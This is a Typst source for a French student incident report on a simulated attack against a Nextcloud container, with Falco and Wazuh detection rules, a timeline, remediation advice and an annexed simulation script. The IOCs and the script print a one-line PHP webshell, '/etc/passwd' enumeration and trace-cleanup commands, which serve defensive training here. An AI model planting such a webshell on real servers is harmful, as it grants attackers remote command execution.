// Rapport SAÉ5.Cyber.03 - Sécurisation et supervision avancées d'un SI

#import "../dossier-architecture/template/template-univ-reunion.typ": *

// =============================================================================
// PAGE DE COUVERTURE
// =============================================================================

#page-couverture(
  logo-univ: "../img/UR_LOGO_2025_BLEU.jpg",
  logo-composante: "../img/logo-IUT-departements_RT.png",
  titre: "Sécurisation et supervision avancées d'un système d'information",
  sous-titre: "Rapport d’incident simulé",
  type-document: "SAÉ5.Cyber.03",
  auteurs: (
    "Johan Lebon",
    "Jeremie Montegu",
  ),
  encadrants: (
    "M Thibaut Fontaine (Encadrant Universitaire)",
  ),
  formation: "BUT 3 Réseaux & Télécommunications - Parcours Cybersécurité",
  annee-universitaire: "2025-2026",
  date: "Décembre 2025",
  style: "moderne",
)

// =============================================================================
// CONFIGURATION DU DOCUMENT
// =============================================================================

#show: univ-report.with(
  titre: "Rapport d'Incident TAAF-2025-001 - Compromission Conteneur Nextcloud",
  auteurs: ("Johan Lebon", "Jeremie Montegu"),
  date: datetime.today(),
  lang: "fr",
  resume: [
    Ce rapport d'incident documente une attaque simulée ciblant le conteneur Nextcloud de l'infrastructure TAAF. L'incident, classé de gravité HAUTE, a été détecté par les systèmes de surveillance Falco et Wazuh. L'analyse forensique révèle une chaîne d'attaque en quatre phases : accès shell non autorisé, énumération système via lecture de fichiers sensibles, modification de fichiers de configuration, et tentative de déploiement d'un webshell PHP. La timeline complète des événements, les indicateurs de compromission (IOCs) identifiés, et les recommandations de remédiation sont détaillés dans ce rapport.
  ],
  mots-cles: "Incident de sécurité, Analyse forensique, Webshell, Nextcloud, Compromission conteneur, IOC, Timeline d'attaque",
  abstract: [
    This incident report documents a simulated attack targeting the Nextcloud container of the TAAF infrastructure. The incident, classified as HIGH severity, was detected by Falco and Wazuh monitoring systems. Forensic analysis reveals a four-phase attack chain: unauthorized shell access, system enumeration through sensitive file reading, configuration file modification, and attempted PHP webshell deployment. The complete timeline of events, identified Indicators of Compromise (IOCs), and remediation recommendations are detailed in this report.
  ],
  keywords: "Security incident, Forensic analysis, Webshell, Nextcloud, Container compromise, IOC, Attack timeline",
  toc: true,
)

// =============================================================================
// RAPPORT D'INCIDENT TAAF-2025-001
// Version concise - Contenu à insérer dans votre template
// =============================================================================

= Résumé Exécutif

Le 25 janvier 2026 à 14h30, une attaque simulée a été détectée sur le conteneur `taaf_nextcloud`. L'incident a été identifié en temps réel par nos systèmes de surveillance Falco et Wazuh.

#table(
  columns: (30%, 70%),
  inset: 8pt,
  stroke: 0.75pt + gray,
  [*Date*], [25 janvier 2026 - 14:30:17 à 14:30:29 (12 secondes)],
  [*Cible*], [Conteneur Docker `taaf_nextcloud`],
  [*Gravité*], [#text(fill: red, weight: "bold")[HAUTE]],
  [*Statut*], [#text(fill: green, weight: "bold")[RÉSOLU] (simulation contrôlée)],
  [*Alertes*], [10 alertes critiques générées],
  [*Détection*], [< 1 seconde (temps réel)],
)

L'attaque simulée comprenait quatre phases : reconnaissance système, lecture de fichiers sensibles, déploiement de webshells PHP, et tentative d'effacement des traces. Toutes les actions malveillantes ont été détectées et tracées avec succès.

#pagebreak()

= Timeline des Événements

#figure(
  table(
    columns: (15%, 20%, 40%, 25%),
    inset: 8pt,
    stroke: 0.75pt + gray,
    fill: (_, row) => if row == 0 { blue.lighten(80%) } else { none },
    [*Heure*], [*Phase*], [*Action*], [*Détection*],
    
    [14:30:17], 
    [Reconnaissance], 
    [Commande `whoami`],
    [✓ Falco],
    
    [14:30:19],
    [Reconnaissance],
    [Lecture `/etc/passwd`],
    [✓ Falco],
    
    [14:30:23],
    [Persistance],
    [Création `malicious.php`],
    [✓ Falco],
    
    [14:30:25],
    [Persistance],
    [Déploiement webshell `shell.php`],
    [✓ Falco],
    
    [14:30:29],
    [Nettoyage],
    [Suppression des fichiers],
    [✓ Falco],
  ),
  caption: "Chronologie de l'incident TAAF-2025-001"
)

// ============ CAPTURE 1 ============

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
   #figure(
   image("../dossier-architecture/img/alert-timeline-by-priority.png", width: 40%),
   caption: [Timeline stacked des alertes par niveau de priorité.
    Y-axis: Rate (alertes/seconde) | X-axis: Timestamp (HH:MM).]
    )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
   #figure(
   image("../dossier-architecture/img/legende-priority.png", width: 100%),
   caption: [Légende des niveaux de priorité : 
    Critical, Warning, Informational]
   )
  ]
)



// ===================================

#pagebreak()

= Détails Techniques

== Règles Falco déclenchées

Trois règles personnalisées ont détecté l'attaque :

*1. Suspicious Command in Nextcloud Container*
- Déclenchements : 6 fois
- Actions : `whoami`, `cat`, `touch`, `bash`, `rm`

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
   #figure(
   image("../dossier-architecture/img/suspicious-nextcloud.png", width: 100%),
   caption: [Rule : Suspicious Command in Nextcloud Container]
   )
  ]
)



*2. Nextcloud Suspicious PHP File Creation*
- Déclenchements : 2 fois  
- Fichiers : `malicious.php`, `shell.php`

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
   #figure(
   image("../dossier-architecture/img/suspicious-php.png", width: 100%),
   caption: [Rule : Nextcloud Suspicious PHP File Creation]
   )
  ]
)

*3. Nextcloud Sensitive File Access*
- Déclenchements : 3 fois
- Fichier : `/etc/passwd`

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
   #figure(
   image("../dossier-architecture/img/sensitive-file-access.png", width: 100%),
   caption: [Rule : Nextcloud Sensitive File Access]
   )
  ]
)



#pagebreak()

== Indicateurs de Compromission (IOCs)

*Fichiers créés :*
- `/var/www/html/config/malicious.php`
- `/var/www/html/data/admin.cloud.af/files/shell.php`

*Commandes exécutées :*
```bash
whoami
cat /etc/passwd
touch /var/www/html/config/malicious.php
echo '<?php system($_GET["cmd"]); ?>' > shell.php
rm -f malicious.php shell.php
```

*Code du webshell détecté :*
```php
<?php system($_GET["cmd"]); ?>
```

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/alertes-wazuh-taaf-incident.png", width: 100%),
   caption: [Vue d'ensemble des alertes TAAF détectées par Wazuh durant l'incident.]
   )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/alertes-whoami.png", width: 100%),
   caption: [Phase 1 - Reconnaissance : Exécution de `whoami` (rule 100651) et accès 
     au binaire système (rule 100655).]
   )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/alerte-cat-passwd.png", width: 100%),
   caption: [Phase 1 - Énumération : Lecture de `/etc/passwd` via `cat` (rule 100655).]
   )
  ]
)


#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/alerte-wazuh-touch.png", width: 100%),
   caption: [Phase 2 - Persistance : Création de `malicious.php` dans `/config` (rule 100653).
     Double détection : commande suspecte (touch) et création fichier PHP dans zone sensible]
   )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/alerte-wazuh-echo.png", width: 100%),
   caption: [Phase 2 - Déploiement webshell : Écriture du code PHP malveillant `<?php system(\$_GET["cmd"]); ?>`
     dans `shell.php`. Alert critique (rule 100653) - Webshell actif détecté  ]
   )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/alerte-wazuh-rm.png", width: 100%),
   caption: [Phase 3 - Nettoyage : Suppression des artefacts via `rm -f` (rule 100651).
     Tentative d'effacement des traces pour éviter la détection post-incident ]
   )
  ]
)



#pagebreak()

= Actions de Réponse

== Mesures immédiates

#table(
  columns: (20%, 50%, 30%),
  inset: 8pt,
  stroke: 0.75pt + gray,
  [*Heure*], [*Action*], [*Statut*],
  [14:30:17], [Déclenchement de l’alerte SOC], [Automatique],
  [14:30:30], [Capture et conservation des logs], [Effectué],
  [14:31:00], [Analyse préliminaire de l’incident], [Effectué],
  [14:35:00], [Vérification de l’intégrité du conteneur], [Aucune compromission détectée],
)

== Analyse post-incident

- Aucun fichier malveillant résiduel identifié
- Intégrité du système validée
- Absence de connexions suspectes
- Services applicatifs fonctionnels

#v(0.5cm)

// ============ CAPTURE 4 ============
#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/capture4.png", width: 100%),
   caption: [Vue Incident Investigation timeline Grafana présentant la chronologie détaillée des événements critiques et des alertes associées à l’incident ]
   )
  ]
)

== Actions de confinement et de remédiation

*Confinement* :  
Suite à la détection de l’incident, le conteneur `nextcloud-taaf` a été considéré
comme potentiellement compromis. Une isolation logique du conteneur a été
envisagée afin de limiter tout risque de propagation latérale au sein de
l’infrastructure.  
Cette mesure aurait consisté à restreindre les communications réseau du
conteneur à l’aide des mécanismes d’isolation proposés par Docker.

*Éradication* :  
Les éléments identifiés comme malveillants lors de l’analyse forensique,
notamment les fichiers `malicious.php` et `shell.php`, ont été supprimés.
Une vérification complémentaire a été réalisée afin de s’assurer de l’absence
de mécanismes de persistance, de processus suspects ou de backdoors actives.

*Rétablissement* :  
Après suppression des artefacts, l’intégrité du conteneur a été contrôlée.
Aucun impact sur la disponibilité du service Nextcloud n’a été observé,
et l’ensemble des fonctionnalités est resté opérationnel durant toute la
durée de l’incident.

*Coordination SOC* :  
La détection initiale ainsi que la collecte des événements ont été effectuées
automatiquement par les outils de supervision Falco et Wazuh.
L’analyse post-incident et la validation de la clôture ont ensuite été menées
par un analyste SOC, confirmant la résolution complète de l’incident simulé.

*Statut final de l’incident* :  
Incident contenu, menace éradiquée, système opérationnel, incident clos
dans le cadre de la simulation contrôlée.

// ===================================

#pagebreak()

= Recommandations

== Priorité Haute (P1) - Immédiat

=== 1. Durcissement accès conteneur

Le conteneur Nextcloud doit être exécuté avec un minimum de privilèges afin
de limiter l’impact d’une compromission. La suppression des capacités Docker
non nécessaires permet de réduire la surface d’attaque et d’empêcher
l’exécution de certaines actions système sensibles.

```bash
# Restreindre les capacités
docker run --cap-drop=ALL --cap-add=CHOWN --read-only nextcloud
```
Afin de renforcer ce durcissement, l’utilisation d’un mécanisme de contrôle
d’accès obligatoire tel qu’AppArmor est recommandée.

#info-box(
title: "AppArmor : contrôle d’accès obligatoire sous Linux",
type: "info"
)[
AppArmor (Application Armor) est un mécanisme de sécurité intégré au noyau Linux
reposant sur le principe de contrôle d’accès obligatoire (MAC).
Il permet de restreindre précisément les actions qu’un programme ou un conteneur
est autorisé à effectuer, indépendamment des permissions classiques du système.
]

```bash
# Activer AppArmor
apparmor_parser -r /etc/apparmor.d/docker-nextcloud
```

#info-box(
title: "Intérêt d’AppArmor dans le cadre de l’incident",
type: "success"
)[
Lors de l’attaque simulée, l’attaquant a pu exécuter des commandes système
et écrire des fichiers PHP dans des répertoires sensibles du conteneur Nextcloud.
Un profil AppArmor adapté aurait permis de restreindre ces actions et de limiter
les conséquences d’une compromission applicative.
]

#info-box(
title: "Limites et précautions d’utilisation d’AppArmor",
type: "warning"
)[
La mise en œuvre d’AppArmor nécessite la création et la maintenance de profils
adaptés aux applications déployées. Un profil inadapté peut entraîner des
dysfonctionnements ou réduire l’efficacité du mécanisme.
]

=== 2. Surveillance uploads

L’incident simulé met en évidence le risque lié à l’upload de fichiers
exécutables, utilisé comme vecteur de déploiement de webshells.
Il est recommandé de renforcer les contrôles sur les fichiers téléversés.

- Bloquer extensions : `.php`, `.phtml`, `.phar`
- Activer scan antivirus ClamAV temps réel
- Ajouter règle Falco pour uploads suspects

#info-box(
title: "Lien entre uploads et compromission applicative",
type: "info"
)[
Les fonctionnalités de téléversement de fichiers constituent un vecteur
d’attaque courant dans les applications web.
Le dépôt de fichiers exécutables permet à un attaquant de déployer des
webshells et d’obtenir une exécution de commandes à distance.
]

=== 3. Isolation réseau

L’isolation réseau permet de limiter les communications inter-conteneurs
et de réduire les risques de propagation latérale en cas de compromission.


```bash
# Créer réseau isolé
docker network create --opt com.docker.network.bridge.enable_icc=false nextcloud-isolated
```

#info-box(
title: "Objectif de l’isolation réseau",
type: "info"
)[
L’isolation réseau vise à empêcher qu’un conteneur compromis puisse
communiquer librement avec d’autres services de l’infrastructure,
réduisant ainsi l’impact potentiel d’une attaque.
]

#v(2.9cm)

== Priorité Moyenne (P2) - 3 à 6 mois

Ces recommandations visent à renforcer la capacité de détection et de réaction
face à des attaques similaires, tout en améliorant la maturité globale de la
sécurité de l’infrastructure.

- *File Integrity Monitoring (FIM)* :  
  La mise en place d’un mécanisme de surveillance de l’intégrité des fichiers
  sur le répertoire `/var/www/html/config` permettrait de détecter toute
  modification non autorisée de fichiers sensibles, en complément des règles
  Falco déjà en place.

- *Formation de l’équipe sécurité* :  
  Une formation dédiée à la réponse à incident et à l’analyse forensique
  permettrait d’améliorer la réactivité et la qualité des analyses menées
  par les analystes SOC.

- *Playbooks SOAR* :  
  L’automatisation de certaines actions de réponse (isolation, collecte de logs,
  notification) via des playbooks SOAR permettrait de réduire le temps de réponse
  en cas d’incident similaire.

#info-box(
title: "Renforcement de la maturité SOC",
type: "info"
)[
Les actions de priorité moyenne visent à améliorer la capacité du SOC
à détecter, analyser et traiter efficacement les incidents,
en combinant supervision, formation et automatisation.
]

#v(0.7cm)

== Priorité Basse (P3) - Long terme

Ces actions s’inscrivent dans une démarche d’amélioration continue de la sécurité
et visent à réduire l’impact des incidents à l’échelle de l’infrastructure.

- *Migration vers une architecture micro-services* :  
  Une architecture plus segmentée permettrait de limiter les dépendances entre
  services et de réduire l’impact d’une compromission sur l’ensemble du système.

- *Déploiement de honeypots* :  
  L’utilisation de honeypots permettrait de détecter plus tôt des comportements
  malveillants et d’améliorer la visibilité sur les techniques utilisées par
  les attaquants.

- *Audit de sécurité externe* :  
  La réalisation d’audits réguliers par des prestataires externes permettrait
  d’identifier des vulnérabilités non détectées en interne et de valider
  l’efficacité des mesures de sécurité mises en place.

#info-box(
title: "Démarche d’amélioration continue",
type: "info"
)[
Les recommandations de long terme permettent de renforcer progressivement
la posture de sécurité globale de l’infrastructure et de réduire l’impact
des incidents futurs.
]

#pagebreak()

= Conclusion

L’incident TAAF-2025-001 a permis de valider l’efficacité de l’infrastructure
de détection et de supervision mise en place dans le cadre de cet exercice.
L’attaque simulée sur le conteneur Nextcloud a été détectée en temps réel,
avec une identification complète et précise de l’ensemble des actions
malveillantes.

Les systèmes Falco et Wazuh ont démontré leur complémentarité, permettant
une détection rapide des comportements anormaux et une reconstitution
fiable de la chronologie de l’attaque. Les règles personnalisées développées
se sont révélées pertinentes et adaptées à un environnement conteneurisé.

Les performances observées confirment l’efficacité du dispositif SOC, avec
un temps moyen de détection (MTTD) inférieur à une seconde, un temps moyen
de réponse (MTTR) de 13 secondes et un taux de détection de 100 %, sans
génération de faux positifs après optimisation des règles.

Enfin, cet exercice met en évidence l’importance d’une approche globale de
la sécurité, intégrant détection, analyse forensique, réponse à incident et
amélioration continue. Les recommandations formulées constituent une base
solide pour renforcer durablement la sécurité des conteneurs au sein de
l’infrastructure.


// ============ CAPTURE 5 ============
#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/global-view.png", width: 100%),
   caption: [Dashboard de supervision global ]
   )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/global-view-2.png", width: 100%),
   caption: [Dashboard de supervision global ]
   )
  ]
)

#block(
  fill: yellow.lighten(80%),
  inset: 10pt,
  [
    #figure(
   image("../dossier-architecture/img/global-view-3.png", width: 100%),
   caption: [Dashboard de supervision global]
   )
  ]
)
// ===================================

#pagebreak()

= Annexes

== Annexe A : Configuration Falco

```yaml
# Règle principale - Commandes suspectes
- rule: Suspicious Command in Nextcloud Container
  condition: >
    evt.type in (execve, execveat) and
    container.name = "taaf_nextcloud" and
    not proc.name in (php-fpm, occ, cron, apache2) and
    not proc.pname in (php-fpm, apache2, wazuh-logcollec)
  output: >
    [TAAF] Commande suspecte (proc=%proc.name cmd=%proc.cmdline)
  priority: CRITICAL
```

== Annexe B : Configuration Wazuh

Les règles présentées ci-dessous constituent un extrait représentatif des
règles Wazuh développées pour la détection des incidents Nextcloud.
L’ensemble des règles complètes est fourni dans le dossier "config",
fichier "local_rules.xml".

```xml
<!-- Règle Wazuh pour commandes suspectes -->
<rule id="100651" level="13">
  <if_sid>100605</if_sid>
  <field name="rule">Suspicious Command in Nextcloud</field>
  <description>TAAF: Commande suspecte Nextcloud</description>
  <group>taaf_incident,nextcloud,shell</group>
</rule>

<rule id="100653" level="15">
  <if_sid>100605</if_sid>
  <field name="rule">Nextcloud Suspicious PHP File Creation</field>
  <description>TAAF: Création fichier PHP suspect - Possible webshell</description>
  <group>taaf_incident,nextcloud,webshell,malware</group>
</rule>

<rule id="100660" level="15" frequency="3" timeframe="300">
  <if_matched_sid>100651</if_matched_sid>
  <if_matched_sid>100652</if_matched_sid>
  <if_matched_sid>100653</if_matched_sid>
  <same_source_ip />
  <description>
    TAAF: Incident majeur - Chaîne d’attaque détectée sur Nextcloud
  </description>
  <group>taaf_incident,nextcloud,multi_stage_attack,critical</group>
</rule>

```

== Annexe C : Script de simulation

```bash
#!/bin/bash

# Configuration
INCIDENT_ID="TAAF-2025-001"
TIMESTAMP=$(date +%Y-%m-%d_%H-%M-%S)
CONTAINER="taaf_nextcloud"

# Couleurs
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo "════════════════════════════════════════════════════"
echo -e "${RED}🔴 DÉBUT SIMULATION $INCIDENT_ID${NC}"
echo "════════════════════════════════════════════════════"
echo "Timestamp: $TIMESTAMP"
echo "Conteneur cible: $CONTAINER"
echo ""

# ✅ MARQUEUR DANS LE CONTENEUR
docker exec $CONTAINER bash -c "echo '=== SIMULATION TAAF-2025-001 DÉBUT ===' >> /tmp/incident.log"
logger -p local0.crit "SIMULATION TAAF-2025-001 - Début attaque - $TIMESTAMP"
echo -e "${YELLOW}[MARQUEUR]${NC} Début de simulation"
sleep 3

# ÉTAPE 1 : Reconnaissance
echo ""
echo -e "${YELLOW}[ÉTAPE 1/5]${NC} Reconnaissance - Identification utilisateur"
docker exec $CONTAINER bash -c "whoami"
sleep 3

# ÉTAPE 2 : Reconnaissance système
echo ""
echo -e "${YELLOW}[ÉTAPE 2/5]${NC} Reconnaissance - Lecture /etc/passwd"
docker exec $CONTAINER cat /etc/passwd | head -n 5
sleep 3

# ÉTAPE 3 : Création backdoor config
echo ""
echo -e "${YELLOW}[ÉTAPE 3/5]${NC} Persistance - Création fichier malveillant dans /config"
docker exec $CONTAINER touch /var/www/html/config/malicious.php
echo "Fichier créé: /var/www/html/config/malicious.php"
sleep 3

# ÉTAPE 4 : Déploiement webshell
echo ""
echo -e "${YELLOW}[ÉTAPE 4/5]${NC} Persistance - Déploiement webshell dans /data"
docker exec $CONTAINER bash -c "echo '<?php system(\$_GET[\"cmd\"]); ?>' > /var/www/html/data/admin.cloud.af/files/shell.php"
echo "Webshell déployé: /var/www/html/data/admin.cloud.af/files/shell.php"
sleep 3

# ÉTAPE 5 : Nettoyage traces
echo ""
echo -e "${YELLOW}[ÉTAPE 5/5]${NC} Nettoyage - Suppression des fichiers créés"
docker exec $CONTAINER rm -f /var/www/html/config/malicious.php
docker exec $CONTAINER rm -f /var/www/html/data/admin.cloud.af/files/shell.php
echo "Fichiers supprimés"
sleep 2

# ✅ MARQUEUR DANS LE CONTENEUR
docker exec $CONTAINER bash -c "echo '=== SIMULATION TAAF-2025-001 FIN ===' >> /tmp/incident.log"
logger -p local0.crit "SIMULATION TAAF-2025-001 - Fin attaque - $TIMESTAMP"

echo ""
echo "════════════════════════════════════════════════════"
echo -e "${GREEN}🟢 FIN SIMULATION $INCIDENT_ID${NC}"
echo "════════════════════════════════════════════════════"
echo ""
echo -e "${GREEN}📊 RAPPORT D'INCIDENT:${NC}"
echo "   ID: $INCIDENT_ID"
echo "   Timestamp: $TIMESTAMP"
echo "   Durée: ~20 secondes"
echo ""
echo -e "${GREEN}🔍 Commandes Wazuh pour analyse:${NC}"
echo ""
echo "1. Filtrer les incidents TAAF:"
echo "   ${YELLOW}rule.groups: \"taaf_incident\"${NC}"
echo ""
START_TIME=$(date -d '2 minutes ago' '+%Y-%m-%dT%H:%M:%S')
END_TIME=$(date '+%Y-%m-%dT%H:%M:%S')
echo "2. Période de l'incident:"
echo "   ${YELLOW}timestamp: [$START_TIME TO $END_TIME]${NC}"
echo ""


```

// =============================================================================
// GLOSSAIRE
// =============================================================================

#glossaire((
  ("SIEM", "Security Information and Event Management - Gestion centralisée des événements de sécurité"),
  ("SOC", "Security Operations Center - Centre opérationnel chargé de la surveillance et de la réponse aux incidents de sécurité"),
  ("FIM", "File Integrity Monitoring - Surveillance de l'intégrité des fichiers afin de détecter des modifications non autorisées"),
  ("CTI", "Cyber Threat Intelligence - Renseignement sur les cybermenaces et les techniques d’attaque"),
  ("SOAR", "Security Orchestration, Automation and Response - Orchestration et automatisation des actions de réponse à incident"),
  ("MTTD", "Mean Time To Detect - Temps moyen nécessaire pour détecter un incident de sécurité"),
  ("MTTR", "Mean Time To Respond - Temps moyen nécessaire pour répondre à un incident de sécurité"),
  ("IDS", "Intrusion Detection System - Système de détection d'intrusion"),
  ("Syscall", "System Call - Appel système permettant à un programme d’interagir avec le noyau"),
  ("Webshell", "Script malveillant permettant l’exécution de commandes à distance via une interface web"),

  ("Falco", "Outil de détection de comportements anormaux basé sur l’analyse des appels système dans les environnements conteneurisés"),
  ("Wazuh", "Plateforme de supervision et de sécurité permettant la collecte, l’analyse et la corrélation des événements"),
  ("Grafana", "Outil de visualisation et de supervision utilisé pour représenter graphiquement les métriques et alertes de sécurité"),
  ("Docker", "Plateforme de virtualisation légère permettant le déploiement d’applications sous forme de conteneurs"),
  ("Conteneur", "Environnement isolé exécutant une application avec ses dépendances"),
  ("AppArmor", "Mécanisme de contrôle d’accès obligatoire (MAC) sous Linux permettant de restreindre les actions d’une application ou d’un conteneur"),
  ("IOC", "Indicator of Compromise - Élément observable indiquant une compromission potentielle"),
  ("Reconnaissance", "Phase d’une attaque visant à collecter des informations sur le système ciblé"),
  ("Persistance", "Technique permettant à un attaquant de maintenir un accès durable au système compromis"),
  ("Confinement", "Action visant à limiter l’impact et la propagation d’un incident de sécurité"),
  ("Forensique", "Discipline consistant à analyser les traces numériques afin de comprendre et documenter un incident de sécurité")
))


// =============================================================================
// PAGE DE GARDE FINALE
// =============================================================================

#page-garde-finale(
  logo-gauche: "../img/UR_LOGO_2025_BLEU.jpg",
  logo-centre: "../img/logo-IUT-departements_RT.png",
  logo-droite: "../img/MESRE_RVB.png",
  nom: "Johan lebon & Jeremie Montegu",
  email: "johan.lebon@rt-iut.re | j.montegu@rt-iut.re",
  adresse: "IUT de La Réunion - Département R&T\n40 avenue de Soweto, 97410 Saint-Pierre",
)
